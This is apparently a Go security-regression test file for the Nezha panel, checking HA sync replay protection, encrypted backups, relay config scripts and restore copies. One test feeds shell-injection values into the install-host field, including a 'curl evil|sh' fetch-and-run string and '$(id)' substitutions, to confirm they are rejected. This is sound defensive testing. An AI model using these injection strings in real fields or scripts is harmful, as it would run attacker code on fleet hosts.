package singleton

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/require"
	"gopkg.in/yaml.v3"
	"gorm.io/gorm"

	"github.com/nezhahq/nezha/model"
)

const auditSyncToken = "super-secret-ha-sync-token-123456"

func setupStandby(t *testing.T) *HAStandbyClass {
	t.Helper()
	origDB, origConf, origServers, origPath := DB, Conf, ServerShared, DatabaseFilePath
	t.Cleanup(func() { DB, Conf, ServerShared, DatabaseFilePath = origDB, origConf, origServers, origPath })
	DB = setupHATestDB(t)
	DatabaseFilePath = filepath.Join(t.TempDir(), "standby.db")
	Conf = &ConfigClass{Config: &model.Config{HA: model.HAConf{StandbyMode: true, StandbySyncToken: auditSyncToken}}}
	ServerShared = NewServerClass()
	return NewHAStandbyClass()
}

func auditSnapshot(at time.Time, tokenVersion uint64) model.HASyncPayload {
	return model.HASyncPayload{
		SchemaVersion: haSyncSchemaVersion, GeneratedAt: at,
		Users:   []model.HASyncUser{{ID: 1, Username: "admin", Role: model.RoleAdmin, TokenVersion: tokenVersion}},
		Servers: []model.HASyncServer{{ID: 5, UserID: 1, Name: "edge", UUID: "00000000-0000-0000-0000-000000000005"}},
	}
}

// The signature stays valid for five minutes. Sending an earlier snapshot again in
// that time must not bring a revoked credential back.
func TestStandbyRejectsReplayedSnapshot(t *testing.T) {
	standby := setupStandby(t)
	now := time.Now().UTC()
	before, err := json.Marshal(auditSnapshot(now.Add(-time.Minute), 1))
	require.NoError(t, err)
	after, err := json.Marshal(auditSnapshot(now, 2))
	require.NoError(t, err)

	_, err = standby.ReceiveSync(before, "")
	require.NoError(t, err)
	_, err = standby.ReceiveSync(after, "")
	require.NoError(t, err)
	for _, replay := range [][]byte{before, after} {
		_, err = standby.ReceiveSync(replay, "")
		require.ErrorContains(t, err, "重放")
	}
	var user model.User
	require.NoError(t, DB.First(&user, 1).Error)
	require.Equal(t, uint64(2), user.TokenVersion)

	old, err := json.Marshal(auditSnapshot(now.Add(-time.Hour), 9))
	require.NoError(t, err)
	_, err = NewHAStandbyClass().ReceiveSync(old, "")
	require.ErrorContains(t, err, "过期", "a restarted standby has no memory of what it applied")
}

// Over plain HTTP the snapshot must be unreadable, and it must never follow a
// redirect to another host.
func TestStandbySyncKeepsCredentialsOffTheWire(t *testing.T) {
	origDB, origConf := DB, Conf
	t.Cleanup(func() { DB, Conf = origDB, origConf })
	DB = setupHATestDB(t)
	require.NoError(t, DB.Create(&model.User{Common: model.Common{ID: 1}, Username: "admin", TOTPSecret: "TOTPSECRETVALUE"}).Error)

	leaked := false
	elsewhere := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) { leaked = true }))
	defer elsewhere.Close()
	var body []byte
	var encoding string
	redirect := false
	receiver := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ = io.ReadAll(r.Body)
		encoding = r.Header.Get(haHeaderEncoding)
		if redirect {
			http.Redirect(w, r, elsewhere.URL, http.StatusTemporaryRedirect)
		}
	}))
	defer receiver.Close()
	conf := &model.Config{HA: model.HAConf{StandbySyncURL: receiver.URL, StandbySyncToken: auditSyncToken}}
	conf.AgentSecretKey = "AGENTSECRETVALUE"
	Conf = &ConfigClass{Config: conf}
	primary := NewHAStandbyClass()

	require.NoError(t, primary.PushSyncToStandby(context.Background()))
	require.NotContains(t, string(body), "TOTPSECRETVALUE")
	require.NotContains(t, string(body), "AGENTSECRETVALUE")
	opened, err := openHASyncBody(auditSyncToken, body)
	require.NoError(t, err)
	require.Contains(t, string(opened), "TOTPSECRETVALUE")
	_, err = openHASyncBody("another-token-another-token", body)
	require.Error(t, err)

	captured := append([]byte(nil), body...)
	standby := setupStandby(t)
	_, err = standby.ReceiveSync(captured, encoding)
	require.NoError(t, err)

	Conf = &ConfigClass{Config: conf}
	DB = setupHATestDB(t)
	redirect = true
	require.Error(t, primary.PushSyncToStandby(context.Background()))
	require.False(t, leaked)
}

func TestHotSyncReplacesPublishedServerRecord(t *testing.T) {
	standby := setupStandby(t)
	now := time.Now().UTC()
	require.NoError(t, standby.ApplySyncPayload(auditSnapshot(now, 1)))
	published, _ := ServerShared.Get(5)
	renamed := auditSnapshot(now, 1)
	renamed.Servers[0].Name = "renamed"
	require.NoError(t, standby.ApplySyncPayload(renamed))
	require.Equal(t, "edge", published.Name, "readers hold this record without a lock")
	current, _ := ServerShared.Get(5)
	require.Equal(t, "renamed", current.Name)
	require.Equal(t, uint64(1), current.GetUserID())
}

func setupRelayAudit(t *testing.T, installHost string) *AgentRelayClass {
	t.Helper()
	origDB, origConf, origServers := DB, Conf, ServerShared
	t.Cleanup(func() { DB, Conf, ServerShared = origDB, origConf, origServers })
	db, err := gorm.Open(openSQLiteDialector(":memory:"), &gorm.Config{})
	require.NoError(t, err)
	require.NoError(t, db.AutoMigrate(&model.AgentRelayNode{}, &model.AgentRelayRoute{}))
	DB = db
	Conf = &ConfigClass{Config: &model.Config{}}
	Conf.InstallHost = installHost
	ServerShared = &ServerClass{class: class[uint64, *model.Server]{list: map[uint64]*model.Server{}}}
	return NewAgentRelayClass()
}

// install_host is free text, and an API token limited to settings may write it.
func TestInstallHostCannotInjectIntoFleetScripts(t *testing.T) {
	for _, host := range []string{"x';curl evil|sh;':20070", "a\nFBLIST\nid\n:20070", "$(id):20070", "h:1;id"} {
		ar := setupRelayAudit(t, host)
		_, err := ar.resolveClientTarget(1, nil)
		require.Error(t, err, host)
		require.Empty(t, ar.BuildFailoverPoolForServer(1, "relay.example:1"), host)
	}
	ar := setupRelayAudit(t, "panel.example:20070")
	target, err := ar.resolveClientTarget(1, nil)
	require.NoError(t, err)
	require.Equal(t, "panel.example:20070", target.server)
}

func TestRelayAddressIsRecognised(t *testing.T) {
	ar := setupRelayAudit(t, "panel.example:20070")
	require.NoError(t, DB.Create(&model.AgentRelayNode{ServerID: 26, ListenPort: 20070, PublicHost: "198.51.100.26", UpstreamAddr: "x:1", Enabled: true}).Error)
	ar.RecordConnectingIP(26, "198.51.100.99")
	require.True(t, ar.IsRelayIP("198.51.100.26"))
	require.True(t, ar.IsRelayIP("::ffff:198.51.100.99"))
	require.False(t, ar.IsRelayIP("203.0.113.1"))
	require.False(t, ar.IsRelayIP(""))
	require.False(t, (*AgentRelayClass)(nil).IsRelayIP("198.51.100.26"))
}

// Run the script that rewrites agent configurations against a real file.
func TestFallbackScriptRewritesConfigSafely(t *testing.T) {
	sh, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no POSIX shell")
	}
	pin := strings.Repeat("ab", 32)
	specs := []haFallbackSpec{
		{Server: "198.51.100.26:20443", TLS: true, InsecureTLS: true, CertPin: pin},
		{Server: "bak.example:20070", Standby: true},
	}
	switchScript := buildClientRouteSwitchScript(clientTargetParams{server: "198.51.100.26:20443", tls: true, insecureTLS: true, disableUDP: true,
		certPin: pin, fallbackServer: "panel.example:20070", fallbackServers: specs[1:]}, "", true)
	deployScript := buildRelayNodeDeployScript(20443, "panel.example:20070", model.RelayModeTLS)
	for name, script := range map[string]string{"pool": buildFallbackPoolOnlyUpdateScript(specs), "route": switchScript, "deploy": deployScript,
		"guard": buildSSHBruteDefenseScript("", "", true)} {
		require.NotRegexp(t, `/tmp/[^ "]*\$\$`, script, "%s uses a predictable file name in /tmp", name)
		check := exec.Command(sh, "-n")
		check.Stdin = strings.NewReader(script)
		out, err := check.CombinedOutput()
		require.NoError(t, err, "%s: %s", name, out)
	}

	run := func(script string) map[string]any {
		dir, stubs := t.TempDir(), t.TempDir()
		config := filepath.ToSlash(filepath.Join(dir, "config.yml"))
		require.NoError(t, os.WriteFile(config, []byte("server: \"old:1\"\nclient_secret: s3cret\ncert_pin: \"primary-pin\"\nfallback_server: \"gone:1\"\nfallback_servers:\n  - server: \"gone:1\"\n    tls: true\n    cert_pin: \"stale\"\nuuid: u-1\n"), 0o600))
		for stub, body := range map[string]string{
			"systemctl":   `[ "$1" = cat ] && echo "ExecStart=/opt/agent -c ` + config + `"; exit 0`,
			"systemd-run": "exit 0", "setsid": "exit 0", "nohup": "exit 0", "sleep": "exit 0", "python3": "exit 0",
		} {
			require.NoError(t, os.WriteFile(filepath.Join(stubs, stub), []byte("#!/bin/sh\n"+body+"\n"), 0o755))
		}
		cmd := exec.Command(sh, "-c", script)
		cmd.Env = append(os.Environ(), "PATH="+stubs+string(os.PathListSeparator)+os.Getenv("PATH"))
		out, err := cmd.CombinedOutput()
		raw, readErr := os.ReadFile(config)
		require.NoError(t, readErr)
		// Without systemd the manual script ends by asking for a manual restart.
		if err != nil {
			require.Contains(t, string(out), "请手动重启", string(out))
		}
		require.NotContains(t, string(raw), "gone:1")
		require.NotContains(t, string(raw), "stale")
		var parsed map[string]any
		require.NoError(t, yaml.Unmarshal(raw, &parsed), string(raw))
		require.Equal(t, "s3cret", parsed["client_secret"])
		require.Equal(t, "u-1", parsed["uuid"])
		return parsed
	}

	pool := run(buildFallbackPoolOnlyUpdateScript(specs))
	require.Equal(t, "old:1", pool["server"])
	require.Equal(t, "primary-pin", pool["cert_pin"], "the primary endpoint is not touched")
	require.Equal(t, pin, pool["fallback_cert_pin"])
	list := pool["fallback_servers"].([]any)
	require.Len(t, list, 2)
	require.Equal(t, pin, list[0].(map[string]any)["cert_pin"])
	require.NotContains(t, list[1].(map[string]any), "cert_pin")

	route := run(switchScript)
	require.Equal(t, "198.51.100.26:20443", route["server"])
	require.Equal(t, pin, route["cert_pin"])
	require.NotContains(t, route, "fallback_cert_pin")
}

func TestTelegramBackupIsNeverSentInPlaintext(t *testing.T) {
	origDB, origAI := DB, AIOpsShared
	t.Cleanup(func() { DB, AIOpsShared = origDB, origAI })
	DB, AIOpsShared = nil, nil
	uploads, notices := 0, 0
	telegram := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasSuffix(r.URL.Path, "/sendDocument") {
			uploads++
		} else {
			notices++
		}
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer telegram.Close()
	backup := &BackupClass{cfg: model.BackupConfig{TelegramBotToken: "1:t", TelegramChatID: "42", TelegramEndpoint: telegram.URL}}
	for _, manual := range []bool{true, false} {
		view, err := backup.SendBackupToTelegram(context.Background(), manual)
		require.ErrorIs(t, err, errPlaintextTelegramBackup)
		require.Equal(t, "error", view.LastBackupStatus)
	}
	require.Zero(t, uploads)
	require.Equal(t, 1, notices, "the skipped scheduled backup must not go unnoticed")

	_, err := backup.UpdateConfig(model.BackupConfigUpdateForm{EncryptPassword: "short"})
	require.ErrorContains(t, err, "12")
	_, err = backup.UpdateConfig(model.BackupConfigUpdateForm{EncryptPassword: "a long passphrase"})
	require.NoError(t, err)
}

// In WAL mode recent commits are not in sqlite.db until a checkpoint.
func TestPreRestoreCopyContainsRecentWrites(t *testing.T) {
	origDB, origConfPath, origDBPath, origConf := DB, ConfigFilePath, DatabaseFilePath, Conf
	t.Cleanup(func() { DB, ConfigFilePath, DatabaseFilePath, Conf = origDB, origConfPath, origDBPath, origConf })
	dir := t.TempDir()
	ConfigFilePath, DatabaseFilePath = filepath.Join(dir, "config.yaml"), filepath.Join(dir, "sqlite.db")
	require.NoError(t, os.WriteFile(ConfigFilePath, []byte("site_name: x\n"), 0o600))
	db, err := gorm.Open(openSQLiteDialector(DatabaseFilePath), &gorm.Config{})
	require.NoError(t, err)
	sqlDB, err := db.DB()
	require.NoError(t, err)
	defer sqlDB.Close()
	DB = db
	Conf = &ConfigClass{Config: &model.Config{}}
	require.NoError(t, db.AutoMigrate(&model.User{}))
	backup := &BackupClass{restartHook: func() { _ = sqlDB.Close() }}
	archive, _, _, _, err := backup.CreateBackupArchive(false, "")
	require.NoError(t, err)

	enableSQLiteWALMode(DatabaseFilePath)
	require.NoError(t, db.Create(&model.User{Username: "written-just-before-restore"}).Error)
	preDir, _, err := backup.RestoreFromArchive(archive, "")
	require.NoError(t, err)
	saved, err := os.ReadFile(filepath.Join(preDir, "sqlite.db"))
	require.NoError(t, err)
	require.Contains(t, string(saved), "written-just-before-restore")
}
